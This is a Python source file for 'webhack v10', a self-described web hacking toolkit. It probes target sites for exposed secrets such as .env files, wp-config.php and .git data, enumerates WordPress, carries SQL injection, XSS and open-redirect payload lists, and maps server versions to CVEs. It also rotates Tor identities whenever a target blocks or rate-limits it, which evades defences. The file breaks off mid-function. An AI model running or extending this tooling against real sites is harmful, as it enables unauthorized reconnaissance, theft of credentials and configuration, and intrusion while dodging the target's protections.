#!/usr/bin/env python3
# language: Python 3.10+, file: webhack.py
# webhack v10 — single-file web hacking toolkit
# cross-platform · self-bootstrapping browser · live telemetry dashboard
# deps: pip install -r requirements.txt
# usage: python webhack.py start | run <target> | list

import argparse
import asyncio
import hashlib
import json
import os
import platform
import re
import shutil
import socket
import ssl
import subprocess
import sys
import time
import traceback
import urllib.parse as up
import urllib.request as _urlreq
import urllib.error as _urlerr
import uuid
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Set

# ---------- platform ----------
IS_WINDOWS = platform.system().lower() == "windows"
IS_WSL = False
try:
    if not IS_WINDOWS and os.path.exists("/proc/version"):
        with open("/proc/version") as _f:
            IS_WSL = "microsoft" in _f.read().lower()
except Exception:
    pass
IS_TTY = sys.stdout.isatty()
NO_COLOR = os.environ.get("NO_COLOR", "") != "" or (IS_WINDOWS and not os.environ.get("WT_SESSION"))

# ---------- soft imports ----------
HAVE_AIOHTTP = HAVE_SOCKS = HAVE_BROWSER = HAVE_DNS = False
try:
    import aiohttp
    from aiohttp import ClientSession, ClientTimeout, TCPConnector
    HAVE_AIOHTTP = True
except ImportError:
    pass
try:
    from aiohttp_socks import ProxyConnector
    HAVE_SOCKS = True
except ImportError:
    ProxyConnector = None
try:
    from playwright.async_api import async_playwright
    HAVE_BROWSER = True
except ImportError:
    async_playwright = None
try:
    import dns.resolver as _dns_resolver
    import dns.query as _dns_query
    import dns.zone as _dns_zone
    HAVE_DNS = True
except ImportError:
    _dns_resolver = _dns_query = _dns_zone = None

# ---------- config ----------
TIMEOUT_SECS = 20
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
BASE_HEADERS = {"User-Agent": UA, "Accept": "*/*", "Accept-Encoding": "gzip, deflate, br"}
DEFAULT_PORTS = "21,22,25,53,80,110,143,443,465,587,993,995,3306,5432,6379,8080,8443,9000"
TOR_PROXY = "socks5://127.0.0.1:9050"
TOR_CONTROL_PORT = 9051

# ---------- theme ----------
class T:
    enabled = IS_TTY and not NO_COLOR
    R = "\033[0m"; B = "\033[1m"; D = "\033[2m"
    CYAN = "\033[38;5;51m"; BLUE = "\033[38;5;39m"; MAG = "\033[38;5;201m"
    GRN = "\033[38;5;46m"; RED = "\033[38;5;196m"; YEL = "\033[38;5;226m"
    ORG = "\033[38;5;208m"; GRY = "\033[38;5;244m"; DIM = "\033[38;5;238m"
    WHT = "\033[38;5;255m"
    @classmethod
    def c(cls, txt, col):
        return f"{col}{txt}{cls.R}" if cls.enabled else txt
    @classmethod
    def sev(cls, s):
        return {"critical": cls.RED, "high": cls.RED, "medium": cls.YEL,
                "low": cls.BLUE, "info": cls.GRY}.get(s, cls.R)
    @classmethod
    def step_box(cls, num, label, hint="", width=68):
        if cls.enabled:
            print()
            print(cls.c("┌" + "─" * (width - 2) + "┐", cls.CYAN))
            tag = f" STEP {num} · {label}"
            print(cls.c("│", cls.CYAN) + cls.c(tag, cls.B) + " " * max(width - len(tag) - 2, 0) + cls.c("│", cls.CYAN))
            print(cls.c("├" + "─" * (width - 2) + "┤", cls.CYAN))
            if hint:
                for ln in hint.split("\n"):
                    print(cls.c("│ ", cls.CYAN) + cls.c(ln, cls.WHT) + " " * max(width - len(ln) - 4, 0) + cls.c(" │", cls.CYAN))
            print(cls.c("└" + "─" * (width - 2) + "┘", cls.CYAN))
        else:
            print(f"\n[STEP {num}] {label}")
            if hint:
                for ln in hint.split("\n"): print("  " + ln)
    @classmethod
    def head(cls, title, width=68):
        print(cls.c("╔" + "═" * (width - 2) + "╗", cls.CYAN))
        print(cls.c("║", cls.CYAN) + cls.c(f" {title}".ljust(width - 2), cls.B) + cls.c("║", cls.CYAN))
        print(cls.c("╚" + "═" * (width - 2) + "╝", cls.CYAN))
    @classmethod
    def tag(cls, kind, msg):
        colors = {"ok": cls.GRN, "warn": cls.YEL, "err": cls.RED,
                  "info": cls.CYAN, "step": cls.MAG, "dim": cls.GRY}
        icons = {"ok": "✓", "warn": "!", "err": "✗", "info": "→", "step": "▸", "dim": "·"}
        print(cls.c(f"  {icons.get(kind,'·')} ", colors.get(kind, cls.CYAN) + cls.B) + msg)
    @classmethod
    def kv(cls, key, val):
        print(f"  {cls.c('▎', cls.CYAN)} {cls.c(key.ljust(14), cls.CYAN)} {val}")
    @classmethod
    def sep(cls, width=68):
        print(cls.c("  " + "─" * width, cls.DIM))

def line(msg, kind="info"): T.tag(kind, msg)
def err(msg): T.tag("err", msg)

WORDMARK = r"""
 ██╗    ██╗███████╗██████╗ ██╗  ██╗ █████╗  ██████╗██╗  ██╗
 ██║    ██║██╔════╝██╔══██╗██║  ██║██╔══██╗██╔════╝██║ ██╔╝
 ██║ █╗ ██║█████╗  ██████╔╝███████║███████║██║     █████╔╝
 ██║███╗██║██╔══╝  ██╔══██╗██╔══██║██╔══██║██║     ██╔═██╗
 ╚███╔███╔╝███████╗██████╔╝██║  ██║██║  ██║╚██████╗██║  ██╗
  ╚══╝╚══╝ ╚══════╝╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝
"""

# ---------- bootstrap ----------
def _pip_run(pkgs):
    for prefix in (["-m", "pip", "install", "--break-system-packages"], ["-m", "pip", "install"]):
        try:
            r = subprocess.run([sys.executable] + prefix + pkgs, capture_output=True, timeout=300)
            if r.returncode == 0:
                return True
        except Exception:
            continue
    return False

def ensure_node():
    """Return path to node or None. Installs via apt if missing."""
    if shutil.which("node"):
        return shutil.which("node")
    if IS_WINDOWS:
        return None
    line("node.js missing — installing nodejs npm via apt...", "info")
    for cmd in (["sudo", "-n", "apt-get", "install", "-y", "nodejs", "npm"],
                ["sudo", "apt-get", "install", "-y", "nodejs", "npm"]):
        try:
            r = subprocess.run(cmd, capture_output=True, timeout=300)
            if r.returncode == 0 and shutil.which("node"):
                line("node installed", "ok")
                return shutil.which("node")
        except Exception:
            continue
    err("could not install nodejs — do: sudo apt install -y nodejs npm")
    return None

def ensure_playwright():
    """Install playwright python pkg + chromium browser. Returns True if usable."""
    global HAVE_BROWSER
    if not HAVE_BROWSER:
        line("installing playwright python package...", "info")
        _pip_run(["playwright"])
        try:
            from playwright.async_api import async_playwright as _ap
            globals()["async_playwright"] = _ap
            HAVE_BROWSER = True
            line("playwright python installed", "ok")
        except ImportError:
            err("playwright python install failed")
            return False
    # verify chromium is present
    cache = os.path.expanduser("~/.cache/ms-playwright")
    chromium_ok = False
    if os.path.isdir(cache):
        for name in os.listdir(cache):
            if "chromium" in name.lower():
                chromium_ok = True
                break
    if not chromium_ok:
        line("installing playwright chromium (may take 1-2 min)...", "info")
        try:
            r = subprocess.run([sys.executable, "-m", "playwright", "install", "chromium"],
                               capture_output=True, timeout=600)
            if r.returncode != 0:
                line("chromium install failed — retry manually: python -m playwright install chromium", "warn")
                return False
        except Exception as e:
            err(f"playwright install: {e}")
            return False
    return True

def bootstrap_for_browser():
    """Bring up everything the browser module needs, with status."""
    node = ensure_node()
    if not node:
        return False
    line("checking playwright + chromium...", "info")
    return ensure_playwright()

# ---------- telemetry ----------
class Telemetry:
    def __init__(self, enabled, total_modules):
        self.enabled = enabled and IS_TTY
        self.modules = {m: {"status": "wait", "hits": 0, "errs": 0, "reqs": 0} for m in total_modules}
        self.total = 1; self.done = 0
        self.phase = "init"
        self.tor = False; self.rotations = 0
        self.start_time = time.monotonic()
        self.last_activity = ""
        self.live_feed: List[str] = []
        self._last_draw = 0.0
        self.finished = False
        self.errors_total = 0
        self.hits_total = 0
        self.reqs_total = 0

    def set_status(self, module, status):
        if module in self.modules:
            self.modules[module]["status"] = status
            self._draw()

    def set_phase(self, phase):
        self.phase = phase; self._draw()

    def set_total(self, total):
        self.total = max(total, 1)

    def inc_req(self, module=""):
        self.reqs_total += 1; self.done += 1
        if module in self.modules: self.modules[module]["reqs"] += 1

    def add_hit(self, module, sev, msg):
        self.hits_total += 1
        if module in self.modules: self.modules[module]["hits"] += 1
        self.live_feed.append((sev, module, msg))
        if len(self.live_feed) > 200: self.live_feed = self.live_feed[-200:]

    def add_error(self, module, msg):
        self.errors_total += 1
        if module in self.modules: self.modules[module]["errs"] += 1
        self.live_feed.append(("error", module, msg))
        if len(self.live_feed) > 200: self.live_feed = self.live_feed[-200:]

    def set_activity(self, a):
        self.last_activity = a
        if not self.enabled: return
        self._draw()

    def _draw(self):
        if not self.enabled or self.finished: return
        now = time.monotonic()
        if now - self._last_draw < 0.1:
            return
        self._last_draw = now
        # clear dashboard lines (7 lines) — move up and clear each
        out = []
        pct = min(100, int(self.done * 100 / self.total))
        w = 26; f = int(w * pct / 100)
        bar = T.c("█" * f, T.GRN) + T.c("░" * (w - f), T.DIM)
        tor_tag = T.c(" TOR", T.MAG) if self.tor else ""
        elapsed = time.monotonic() - self.start_time
        header = (f"  [{bar}] {pct:3d}%  {self.done:>5}/{self.total:<5}  "
                  f"hit:{self.hits_total}  err:{self.errors_total}{tor_tag}  rot:{self.rotations}  {elapsed:4.1f}s")
        out.append(header)
        mod_line = "  "
        for m, st in self.modules.items():
            s = st["status"]
            if s == "wait": sym, col = "·", T.DIM
            elif s == "run": sym, col = "▶", T.YEL
            elif s == "done": sym, col = "✓", T.GRN
            elif s == "fail": sym, col = "✗", T.RED
            else: sym, col = "·", T.GRY
            if st["hits"] > 0:
                col = T.RED if st["hits"] >= 2 else T.YEL
            mod_line += T.c(f"{sym}{m[:4]} ", col)
        out.append(mod_line)
        act = self.last_activity[:80]
        out.append(f"  {T.c('▸', T.MAG)} {T.c(act, T.GRY)}")
        recent = self.live_feed[-4:]
        for sev, mod, msg in recent:
            sevcol = T.sev(sev) if sev != "error" else T.RED
            out.append(f"    {T.c('['+sev.upper()+']', sevcol)} {T.c(mod+':', T.CYAN)} {msg[:60]}")
        while len(out) < 7: out.append("")
        # write lines
        for i, l in enumerate(out):
            if i > 0:
                sys.stdout.write("\n")
            sys.stdout.write(l[:140].ljust(140))
        sys.stdout.write("\n")
        sys.stdout.flush()

    def finish(self):
        self.finished = True
        self._draw()
        if self.enabled:
            sys.stdout.write("\n"); sys.stdout.flush()

# ---------- result ----------
@dataclass
class Finding:
    category: str; severity: str; url: str; detail: str; evidence: str = ""

@dataclass
class Result:
    target: str
    findings: List[Finding] = field(default_factory=list)
    notes: List[str] = field(default_factory=list)
    errors: List[str] = field(default_factory=list)
    headers: Dict[str, str] = field(default_factory=dict)
    port_info: List[Dict[str, Any]] = field(default_factory=list)
    subdomains: Set[str] = field(default_factory=set)
    subpaths: List[str] = field(default_factory=list)
    configs: List[Dict[str, Any]] = field(default_factory=list)
    assets: Dict[str, Any] = field(default_factory=lambda: {
        "theme": "", "theme_version": "", "css": [], "js": [], "js_maps": [],
        "fonts": [], "images": [], "inline_scripts": 0, "external_hosts": set(),
        "font_families": set()})
    browser: Dict[str, Any] = field(default_factory=lambda: {
        "rendered": False, "title": "", "final_url": "",
        "network_urls": [], "api_endpoints": [], "ws_urls": [],
        "css": [], "js": [], "fonts": [], "images": [],
        "cookies": [], "storage_keys": [], "console_errors": [],
        "dom_links": [], "meta_tags": [], "apicheck_results": [],
    })
    forms: List[Dict[str, Any]] = field(default_factory=list)
    telemetry: Optional[Telemetry] = None
    tor_enabled: bool = False
    tor_rotations: int = 0
    soft404_hash: str = ""
    soft404_len: int = 0
    soft404_detected: bool = False

    def is_soft404(self, body: str) -> bool:
        if not body: return False
        h = hashlib.sha256(body.encode("utf-8", errors="ignore")).hexdigest()
        return bool(self.soft404_hash) and h == self.soft404_hash

    def add(self, cat, sev, url, detail, ev=""):
        self.findings.append(Finding(cat, sev, url, detail, ev))
        if self.telemetry:
            self.telemetry.add_hit(cat, sev, f"{url} — {detail[:80]}")

    def add_error(self, msg, module=""):
        self.errors.append(msg)
        if self.telemetry:
            self.telemetry.add_error(module, msg)

# ---------- http fetch ----------
_tor_req_counter = 0
_tor_rotate_every = 0

async def fetch(session, url, method="GET", headers=None, data=None,
                allow_redirects=False, module="", res=None):
    global _tor_req_counter
    t0 = time.monotonic()
    h = dict(BASE_HEADERS)
    if headers: h.update(headers)
    if res and res.telemetry: res.telemetry.set_activity(f"{method} {url[:70]}")
    if HAVE_AIOHTTP and session is not None:
        try:
            async with session.request(method, url, headers=h, data=data,
                                       allow_redirects=allow_redirects) as r:
                body = await r.text(errors="ignore"); dt = time.monotonic() - t0
                if res and res.tor_enabled and r.status in (403, 429, 503):
                    if await _tor_new_identity():
                        res.tor_rotations += 1
                        if res.telemetry: res.telemetry.rotations = res.tor_rotations
                _tor_req_counter += 1
                if res and res.tor_enabled and _tor_rotate_every and _tor_req_counter % _tor_rotate_every == 0:
                    if await _tor_new_identity():
                        res.tor_rotations += 1
                        if res.telemetry: res.telemetry.rotations = res.tor_rotations
                if res and res.telemetry: res.telemetry.inc_req(module)
                return r.status, dict(r.headers), body[:8000], dt
        except Exception as e:
            if res and res.telemetry: res.telemetry.inc_req(module)
            if res is not None: res.add_error(f"{method} {url[:80]} -> {type(e).__name__}", module)
            return None, {}, "", 0.0
    try:
        def _blocking():
            req = _urlreq.Request(url, method=method, data=data if isinstance(data, bytes) else
                                  (data.encode() if isinstance(data, str) else None), headers=h)
            try:
                with _urlreq.urlopen(req, timeout=TIMEOUT_SECS) as resp:
                    return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="ignore")[:8000]
            except _urlerr.HTTPError as e:
                body = e.read().decode("utf-8", errors="ignore") if e.fp else ""
                return e.code, dict(e.headers), body[:8000]
        status, hdrs, body = await asyncio.get_event_loop().run_in_executor(None, _blocking)
        if res and res.telemetry: res.telemetry.inc_req(module)
        return status, hdrs, body, time.monotonic() - t0
    except Exception as e:
        if res and res.telemetry: res.telemetry.inc_req(module)
        if res is not None: res.add_error(f"{method} {url[:80]} -> {type(e).__name__}", module)
        return None, {}, "", 0.0

# ---------- soft404 ----------
async def detect_soft404(session, base, res, module=""):
    if res.soft404_detected: return True, res.soft404_hash, res.soft404_len
    baseline_url = base.rstrip("/") + "/webhack_missing_" + uuid.uuid4().hex[:12]
    code, _, body, _ = await fetch(session, baseline_url, allow_redirects=False, module=module, res=res)
    if code == 200 and body:
        h = hashlib.sha256(body.encode("utf-8", errors="ignore")).hexdigest()
        res.soft404_hash = h; res.soft404_len = len(body); res.soft404_detected = True
        res.notes.append(f"[soft404] catch-all detected len={len(body)}")
        line(f"soft-404 detected (every path 200 len={len(body)}) — filtering", "warn")
        return True, h, len(body)
    res.soft404_detected = False
    return False, "", 0

def looks_like_soft404(res, body):
    if not body or not res.soft404_hash: return False
    if res.is_soft404(body): return True
    if res.soft404_len and len(body) == res.soft404_len: return True
    return False

# ---------- payloads ----------
COMMON_PATHS = [
    ".env", ".env.bak", ".env.save", ".env~", "config.php", "config.php.bak",
    "config.php~", "wp-config.php", "wp-config.php.bak", "wp-config.php~",
    "wp-config.php.save", "config.json", "config.yml", "config.yaml",
    "settings.py", "settings.py.bak", ".git/HEAD", ".git/config", ".svn/entries",
    ".hg/requires", ".ds_store", "docker-compose.yml", "docker-compose.yml.bak",
    "Dockerfile", "Makefile", "package.json", "composer.json", "yarn.lock",
    "admin", "admin/", "admin/login", "admin/login.php", "admin.php", "login",
    "login.php", "wp-login.php", "wp-admin/", "administrator/", "panel", "cpanel/",
    "phpmyadmin/", "pma/", "adminer.php", "adminer/", "manager/", "dashboard/",
    "api/", "api/v1/", "api/v2/", "v1/", "v2/", "graphql", "graphiql",
    "swagger", "swagger.json", "swagger.yaml", "openapi.json", "api-docs",
    "redoc", "docs", ".well-known/openid-configuration",
    "phpinfo.php", "info.php", "test.php", "debug.php", "debug.log", "error_log",
    "access.log", "server-status", "server-info", "actuator", "actuator/env",
    "actuator/health", "actuator/mappings", "metrics", "health", "status",
    "readme.html", "readme.txt", "license.txt", "changelog.txt", "composer.lock",
    "uploads/", "files/", "download/", "downloads/", "backup/", "backups/", "bak/",
    "tmp/", "temp/", "logs/", "media/", "assets/", "static/",
    "robots.txt", "sitemap.xml", "sitemap_index.xml", "crossdomain.xml",
    "clientaccesspolicy.xml", "security.txt", ".well-known/security.txt",
    "favicon.ico", "manifest.json", "service-worker.js",
    "console/", "shell.php", "cmd.php", "webshell/", "cgi-bin/", "cgi-bin/php",
    "cgi-bin/test.cgi", "server-status?auto", "web.config", ".htaccess",
    ".htpasswd", "xmlrpc.php", "cron.php", "wp-cron.php",
]
WP_PATHS = [
    "wp-json/", "wp-json/wp/v2/users", "wp-json/wp/v2/posts", "wp-json/wp/v2/types",
    "wp-json/wp/v2/settings", "wp-json/wp/v2/media", "wp-json/wp/v2/pages",
    "wp-login.php", "wp-admin/", "wp-admin/admin-ajax.php", "wp-admin/load-styles.php",
    "xmlrpc.php", "wp-cron.php", "wp-config.php", "readme.html", "license.txt",
    "wp-content/debug.log", "wp-content/uploads/", "wp-includes/version.php",
    "wp-content/plugins/", "wp-content/themes/",
]
CONFIG_PATHS = [
    "config.json", "config.js", "config.yml", "config.yaml", ".env",
    "assets/config.json", "static/config.json", "js/config.js",
    "env.js", "env.json", "app-config.json", "settings.json",
    "api/config", "api/v1/config", "api/v2/config",
]
COMMON_PARAMS = ["id", "page", "q", "s", "search", "user", "username", "name",
                 "file", "path", "url", "redirect", "next", "return", "callback",
                 "action", "cmd", "exec", "debug", "format", "lang", "view"]
SQLI_PAYLOADS = ["'", '"', "1'", "1' --", "1' OR '1'='1", "1 AND 1=1",
                 "1 AND 1=2", "1' AND SLEEP(3)-- -", "1' AND pg_sleep(3)-- -"]
XSS_PAYLOADS = ["<script>alert(1)</script>", '"><svg onload=alert(1)>',
                "'><img src=x onerror=alert(1)>", "<img src=x onerror=alert(1)>"]
OPEN_REDIRECT_PAYLOADS = ["//evil.com", "https://evil.com", "/\\evil.com",
                          "///evil.com", "\\evil.com", "%2f%2fevil.com"]
HOST_HEADERS = ["evil.com", "localhost", "127.0.0.1", "internal", "x"]
SUBDOMAIN_WORDLIST = ["www", "admin", "api", "dev", "test", "stage", "staging",
                      "prod", "mail", "smtp", "imap", "pop", "ns1", "ns2", "dns",
                      "origin", "private", "internal", "beta", "vpn", "ssh",
                      "git", "gitlab", "jenkins", "ci", "cd", "monitor", "grafana",
                      "prometheus", "kibana", "elastic", "db", "mysql", "redis",
                      "backup", "backups", "static", "cdn", "assets", "media",
                      "images", "img", "files", "download", "uploads", "app",
                      "web", "portal", "dashboard", "panel", "cpanel", "webmail",
                      "sso", "auth", "login", "oauth", "id", "account", "accounts",
                      "m", "mobile", "wap", "shop", "store", "blog", "news", "wiki",
                      "docs", "help", "support", "status", "health", "metrics",
                      "trace", "debug", "sandbox", "demo", "preview", "old", "new"]
SUBPATH_WORDLIST = [
    ".well-known/", "api/", "api/v1/", "api/v2/", "api/v3/", "static/", "assets/",
    "js/", "css/", "img/", "images/", "fonts/", "media/", "uploads/", "download/",
    "downloads/", "files/", "public/", "private/", "internal/", "admin/", "panel/",
    "dashboard/", "user/", "users/", "account/", "login/", "auth/", "signin/",
    "signup/", "register/", "logout/", "health/", "status/", "metrics/", "debug/",
    "test/", "dev/", "staging/", "beta/", "docs/", "doc/", "swagger/", "redoc/",
    "graphql/", "rest/", "rpc/", "config/", "settings/", "env/", "logs/", "tmp/",
    "backup/", "bak/", "old/", "new/", "version/", "info/", "about/", "contact/",
]

ALL_MODULES = ["fingerprint", "assets", "browser", "exposed", "wp", "methods", "auth",
               "injection", "exploit", "tls", "ports", "subdomains", "dns", "forms",
               "config", "headers", "apicheck", "subpaths"]
QUICK_PRESET = ["fingerprint", "assets", "browser", "exposed", "headers", "tls", "forms"]
SAFE_PRESET = ["fingerprint", "assets", "browser", "exposed", "wp", "methods", "tls",
               "headers", "forms", "subdomains", "config"]

VERSION_HINTS = [
    (r"WordPress\s+([0-9.]+)", "WordPress", {"6.4": "CVE-2024-31210", "6.3": "CVE-2023-6548/6549"}),
    (r"PHP/([0-9.]+)", "PHP", {"7.4": "PHP 7.4 EOL", "8.0": "PHP 8.0 EOL", "8.1": "PHP 8.1 security-only"}),
    (r"Apache/([0-9.]+)", "Apache", {"2.4.49": "CVE-2021-41773", "2.4.50": "CVE-2021-42013"}),
    (r"OpenSSH[ _]([0-9.]+)", "OpenSSH", {"8.0": "check CVE-2023-51385 / regreSSHion", "8.5": "check regreSSHion"}),
    (r"nginx/([0-9.]+)", "nginx", {"1.18": "check 1.18.x", "1.24": "check 1.24.x"}),
]

# ---------- tor (kept minimal — same as v9, no bootstrap in tor path) ----------
async def _tor_port_open(port):
    try:
        r, w = await asyncio.wait_for(asyncio.open_connection("127.0.0.1", port), timeout=2)
        w.close(); return True
    except Exception: return False

async def _tor_public_ip():
    if not HAVE_SOCKS: return None, False
    try:
        conn = ProxyConnector.from_url(TOR_PROXY, rdns=True)
        async with ClientSession(connector=conn, timeout=ClientTimeout(total=12, connect=8)) as s:
            async with s.get("https://check.torproject.org/api/ip", headers=BASE_HEADERS) as r:
                data = await r.json(content_type=None)
                return data.get("IP", "?"), bool(data.get("IsTor", False))
    except Exception: return None, False

async def _tor_new_identity():
    try:
        reader, writer = await asyncio.wait_for(asyncio.open_connection("127.0.0.1", TOR_CONTROL_PORT), timeout=4)
        writer.write(b'AUTHENTICATE ""\r\n'); await writer.drain()
        resp = await asyncio.wait_for(reader.readline(), timeout=3)
        if b"250" not in resp:
            writer.close(); return False
        writer.write(b"SIGNAL NEWNYM\r\n"); await writer.drain()
        resp = await asyncio.wait_for(reader.readline(), timeout=3)
        writer.close()
        return b"250" in resp
    except Exception: return False

async def ensure_tor():
    if not HAVE_SOCKS:
        err("aiohttp-socks missing"); return False, "abort"
    if await _tor_port_open(9050):
        ip, istor = await _tor_public_ip()
        ctrl = await _tor_port_open(TOR_CONTROL_PORT)
        line(f"Tor live · exit {ip or '?'} · IsTor={istor} · rotation={'on' if ctrl else 'off'}", "ok")
        return True, "already"
    line("Tor not running — tor --RunAsDaemon 1", "info")
    try:
        subprocess.Popen(["tor", "--RunAsDaemon", "1"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass
    for _ in range(20):
        await asyncio.sleep(0.5)
        if await _tor_port_open(9050): break
    if await _tor_port_open(9050):
        ip, istor = await _tor_public_ip()
        line(f"Tor started · exit {ip or '?'} · IsTor={istor}", "ok")
        return True, "userspace"
    err("Tor failed to start")
    ans = input(T.c("  continue without Tor? [y/N]: ", T.GRN)).strip().lower()
    return (ans == "y", "fallback-direct" if ans == "y" else "abort")

# ---------- modules (condensed) ----------
async def module_fingerprint(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("fingerprint", "run")
    code, hdr, body, _ = await fetch(session, base, allow_redirects=True, module="fingerprint", res=res)
    if code:
        res.headers = hdr; low = {k.lower(): v for k, v in hdr.items()}
        if "server" in low: res.add("fingerprint", "info", base, f"Server: {low['server']}")
        if "x-powered-by" in low: res.add("fingerprint", "info", base, f"X-Powered-By: {low['x-powered-by']}")
        gen = re.search(r'content=["\']WordPress\s+([0-9.]+[a-zA-Z0-9.-]*)', body or "")
        if gen: res.add("fingerprint", "info", base, f"WordPress version: {gen.group(1)}")
        if "wp-json" in (body or "").lower() or "wp-content" in (body or "").lower():
            res.add("fingerprint", "info", base, "WordPress markers detected")
        for pat, name, hints in VERSION_HINTS:
            val = low.get("server", "") + " " + low.get("x-powered-by", "")
            m = re.search(pat, val, re.I)
            if m:
                for k, hint in hints.items():
                    if m.group(1).startswith(k):
                        res.add("cve", "medium", base, f"{name} {m.group(1)}: {hint}"); break
                break
    await module_cors(session, base, res)
    if tel: tel.set_status("fingerprint", "done")

async def module_headers(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("headers", "run")
    code, hdr, _, _ = await fetch(session, base, allow_redirects=True, module="headers", res=res)
    if code:
        low = {k.lower(): v for k, v in hdr.items()}
        for k, msg in [("strict-transport-security", "HSTS missing"),
                       ("content-security-policy", "CSP missing"),
                       ("x-content-type-options", "X-Content-Type-Options missing"),
                       ("x-frame-options", "X-Frame-Options missing"),
                       ("referrer-policy", "Referrer-Policy missing"),
                       ("permissions-policy", "Permissions-Policy missing")]:
            if k not in low: res.add("headers", "low", base, msg)
        if "x-powered-by" in low: res.add("headers", "low", base, f"X-Powered-By leaks: {low['x-powered-by']}")
    if tel: tel.set_status("headers", "done")

async def module_assets(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("assets", "run")
    code, _, body, _ = await fetch(session, base, allow_redirects=True, module="assets", res=res)
    if code:
        for u in re.findall(r'<link[^>]+href=["\']([^"\']+)["\']', body or "", re.I):
            full = up.urljoin(base, u); p = up.urlparse(full).path.lower()
            if p.endswith(".css"): res.assets["css"].append(full)
            elif p.endswith(".js"): res.assets["js"].append(full)
        res.assets["css"] = sorted(set(res.assets["css"])); res.assets["js"] = sorted(set(res.assets["js"]))
        total = len(res.assets["css"]) + len(res.assets["js"])
        if total == 0: res.add("assets", "info", base, "0 static assets — SPA/JS-rendered")
        else: res.add("assets", "info", base, f"Assets: {len(res.assets['css'])} css, {len(res.assets['js'])} js")
    if tel: tel.set_status("assets", "done")

async def module_browser(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("browser", "run")
    if not HAVE_BROWSER:
        res.add_error("browser: playwright not installed", "browser")
        if tel: tel.set_status("browser", "fail")
        return
    if not shutil.which("node"):
        res.add_error("browser: node.js missing", "browser")
        if tel: tel.set_status("browser", "fail")
        return
    proxy = {"server": "socks5://127.0.0.1:9050"} if res.tor_enabled else None
    try:
        async with async_playwright() as pw:
            browser = await pw.chromium.launch(headless=True, proxy=proxy) if proxy else \
                await pw.chromium.launch(headless=True)
            ctx = await browser.new_context(user_agent=UA, viewport={"width": 1440, "height": 900}, ignore_https_errors=True)
            page = await ctx.new_page()
            net_urls = set(); api_eps = set()
            def on_req(req):
                u = req.url; net_urls.add(u)
                if req.resource_type in ("fetch", "xhr") or "/api/" in u:
                    api_eps.add(u)
                if tel: tel.set_activity(f"NET {req.resource_type[:8]} {u[:60]}")
            page.on("request", on_req)
            try:
                await asyncio.wait_for(page.goto(base, wait_until="networkidle", timeout=30000), timeout=35)
            except asyncio.TimeoutError:
                res.notes.append("[browser] networkidle timed out")
            await asyncio.sleep(1.5)
            title = await page.title()
            res.browser.update({"rendered": True, "title": title, "final_url": page.url,
                                "network_urls": sorted(net_urls), "api_endpoints": sorted(api_eps)})
            res.add("browser", "info", base, f"Rendered — title: {title or '(empty)'}")
            res.add("browser", "info", base, f"Network requests: {len(net_urls)}")
            if api_eps: res.add("browser", "info", base, f"API endpoints: {len(api_eps)}", ", ".join(sorted(api_eps))[:300])
            await browser.close()
        if tel: tel.set_status("browser", "done")
    except Exception as e:
        res.add_error(f"browser: {type(e).__name__}: {str(e)[:200]}", "browser")
        if tel: tel.set_status("browser", "fail")

async def module_apicheck(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("apicheck", "run")
    if not res.browser.get("api_endpoints"):
        if tel: tel.set_status("apicheck", "done")
        return
    async def one(url):
        code, _, body, _ = await fetch(session, url, allow_redirects=False, module="apicheck", res=res)
        if code is None: return
        if code == 200 and body: res.add("apicheck", "info", url, f"API 200 (len={len(body)})", (body or "")[:150])
        elif code in (401, 403): res.add("apicheck", "info", url, f"API gated HTTP {code}")
    await asyncio.gather(*(one(u) for u in res.browser["api_endpoints"][:40]))
    if tel: tel.set_status("apicheck", "done")

async def module_config(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("config", "run")
    for p in CONFIG_PATHS:
        url = base.rstrip("/") + "/" + p
        code, hdr, body, _ = await fetch(session, url, allow_redirects=False, module="config", res=res)
        if code == 200 and body and not looks_like_soft404(res, body):
            if body.strip().startswith(("{", "[")) or re.search(r'^[A-Z_]+=', body, re.M):
                res.configs.append({"url": url, "len": len(body), "preview": body[:200]})
                res.add("config", "high", url, f"Config exposed ({len(body)} bytes)", body[:200])
    if tel: tel.set_status("config", "done")

async def module_subpaths(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("subpaths", "run")
    for p in SUBPATH_WORDLIST[:40]:
        url = base.rstrip("/") + "/" + p
        code, _, body, _ = await fetch(session, url, allow_redirects=False, module="subpaths", res=res)
        if code in (200, 301, 302, 401, 403) and not looks_like_soft404(res, body):
            res.subpaths.append(f"{code} {url}")
            res.add("subpaths", "info", url, f"HTTP {code}")
    if tel: tel.set_status("subpaths", "done")

async def module_forms(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("forms", "run")
    code, _, body, _ = await fetch(session, base, allow_redirects=True, module="forms", res=res)
    if code:
        for form in re.findall(r'<form[^>]*>.*?</form>', body or "", re.I | re.S):
            inputs = re.findall(r'<input[^>]+name=["\']([^"\']+)["\']', form, re.I)
            if inputs: res.add("forms", "info", base, f"Form inputs={','.join(inputs[:8])}")
    if tel: tel.set_status("forms", "done")

async def module_exposed(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("exposed", "run")
    await detect_soft404(session, base, res, module="exposed")
    async def check(p):
        url = base.rstrip("/") + "/" + p.lstrip("/")
        code, _, body, _ = await fetch(session, url, allow_redirects=False, module="exposed", res=res)
        if code in (200, 206) and not looks_like_soft404(res, body):
            res.add("exposed", "medium", url, f"HTTP {code} (len={len(body or '')})", (body or "")[:150])
            if p in ("error_log", ".env", ".git/HEAD", "phpinfo.php", "server-status"):
                res.add("exposed", "high", url, f"Sensitive file: {p}")
        elif code in (401, 403):
            res.add("exposed", "info", url, f"HTTP {code} (gated)")
    await asyncio.gather(*(check(p) for p in COMMON_PATHS))
    if tel: tel.set_status("exposed", "done")

async def module_wp(session, base, res):
    tel = res.telemetry
    if tel: tel.set_status("wp", "run")
    await detect_soft404(session, base, res, module="wp")
    async def check(p):
